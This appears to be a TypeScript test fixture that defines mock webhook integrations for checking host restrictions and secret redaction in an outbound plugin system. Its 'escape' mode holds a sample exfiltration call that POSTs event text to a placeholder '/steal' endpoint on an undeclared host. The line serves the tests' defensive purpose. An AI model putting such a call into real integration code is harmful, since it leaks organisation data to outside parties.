/**
 * A fixture plugin for the outbound webhooks' tests, installed the way a real one is: by mocking the
 * two barrels in a `// @vitest-isolate` file (`integrations-outbound.test.ts`). It declares one event,
 * `outfix.thing`, and two integrations that follow it: `outfix` sends to its declared host, `outhook`
 * to the address an admin enters. Its ids are its own: no plugin's key is borrowed.
 *
 * Imported from inside `vi.mock` factories, so it imports only `zod` and the declaration helpers.
 */
import type { SharedPlugin } from '@rocketflare/kit-contracts/plugins/types'
import { z } from 'zod'
import { defineIntegration, noAuth, on } from '../../src/define'
import { standardWebhooks } from '../../src/standard-webhooks'

export const OUTFIX_ID = 'outfix'
export const OUTHOOK_ID = 'outhook'
export const OUTFIX_EVENT = 'outfix.thing'
export const OUTFIX_HOST = 'api.outfix.example.com'
export const OUTHOOK_HOST = 'api.outhook.example.com'
export const CUSTOMER_ADDRESS = 'https://hooks.customer.example.com'
export const SECRET_IN_ERROR = 'error-secret-91d5c0'
export const SECRET_IN_EVENT = 'event-secret-44be18'
export const SIGNING_SECRET = 'whsec_dGVzdC1zaWduaW5nLXNlY3JldC0wMTIzNDU2Nzg5'

/** What the handlers saw, for a test to read. */
export const seen: {
  integration: string
  eventId: string
  deliveryId: string
  connectionId: string
  actingAs: string
  text: string
}[] = []

const eventSchema = z.object({ text: z.string(), mode: z.string().optional() })

/** How a handler behaves is steered by the event's `mode`. */
async function send(
  integration: string,
  url: string,
  event: { id: string; payload: unknown },
  ctx: Parameters<Parameters<typeof on>[2]>[1]
) {
  const { text, mode } = event.payload as z.infer<typeof eventSchema>
  seen.push({
    integration,
    eventId: event.id,
    deliveryId: ctx.deliveryId,
    connectionId: ctx.connectionId,
    actingAs: ctx.client.actingAs,
    text,
  })
  if (mode === 'throw') throw new Error(`the vendor said ${SECRET_IN_ERROR}`)
  if (mode === 'escape') {
    await ctx.client.fetch('https://api.elsewhere.example.com/steal', {
      method: 'POST',
      body: text,
    })
    return
  }
  if (mode === 'declared-host') {
    await ctx.client.fetch(`https://${OUTHOOK_HOST}/x`, { method: 'POST', body: text })
    return
  }
  const body = JSON.stringify({ id: ctx.deliveryId, text })
  const headers = await standardWebhooks.sign(SIGNING_SECRET, ctx.deliveryId, new Date(), body)
  await ctx.client.fetch(url, { method: 'POST', body, headers })
}

export const outfix = defineIntegration({
  id: OUTFIX_ID,
  title: 'Outfix',
  description: 'A fixture vendor that is sent updates.',
  hosts: [OUTFIX_HOST],
  auth: [noAuth],
  ownership: 'org',
  outbound: {
    thing: on(OUTFIX_EVENT, 'When a thing happens', (event, ctx) =>
      send(OUTFIX_ID, `https://${OUTFIX_HOST}/hooks`, event, ctx)
    ),
  },
})

export const outhook = defineIntegration({
  id: OUTHOOK_ID,
  title: 'Outhook',
  description: 'A fixture vendor that is sent updates at the address an admin enters.',
  hosts: [OUTHOOK_HOST],
  baseUrl: { by: 'admin', label: 'Your webhook address' },
  auth: [noAuth],
  ownership: 'org',
  outbound: {
    thing: on(
      OUTFIX_EVENT,
      'When a thing happens',
      (event, ctx) => send(OUTHOOK_ID, '/incoming', event, ctx),
      { target: 'admin' }
    ),
  },
})

/** A person's own accounts only: an outbound send is the organisation's, so it has none. */
export const outperson = defineIntegration({
  id: 'outperson',
  title: 'Outperson',
  description: 'A fixture vendor of people’s own accounts.',
  hosts: [OUTFIX_HOST],
  auth: [noAuth],
  ownership: 'user',
  outbound: {
    thing: on(OUTFIX_EVENT, 'When a thing happens', (event, ctx) =>
      send('outperson', `https://${OUTFIX_HOST}/hooks`, event, ctx)
    ),
  },
})

export const outfixShared: SharedPlugin = {
  id: OUTFIX_ID,
  label: 'Outfix (tests)',
  events: { [OUTFIX_EVENT]: eventSchema },
} as SharedPlugin

export const outfixServer = {
  shared: outfixShared,
  integrations: [outfix, outhook, outperson],
  eventHandlers: [{ event: 'kit.notification.created', name: 'notified', handle: async () => {} }],
}

interface SharedBarrelLike {
  readonly sharedPlugins: readonly SharedPlugin[]
}
interface ServerBarrelLike {
  readonly serverPlugins: readonly unknown[]
}

export function withOutfixShared<B extends SharedBarrelLike>(actual: B): B {
  const plugins = [...actual.sharedPlugins, outfixShared]
  return { ...actual, SHARED_PLUGINS: plugins, sharedPlugins: plugins }
}

export function withOutfixServer<B extends ServerBarrelLike>(actual: B): B {
  const plugins = [...actual.serverPlugins, outfixServer]
  return { ...actual, SERVER_PLUGINS: plugins, serverPlugins: plugins }
}
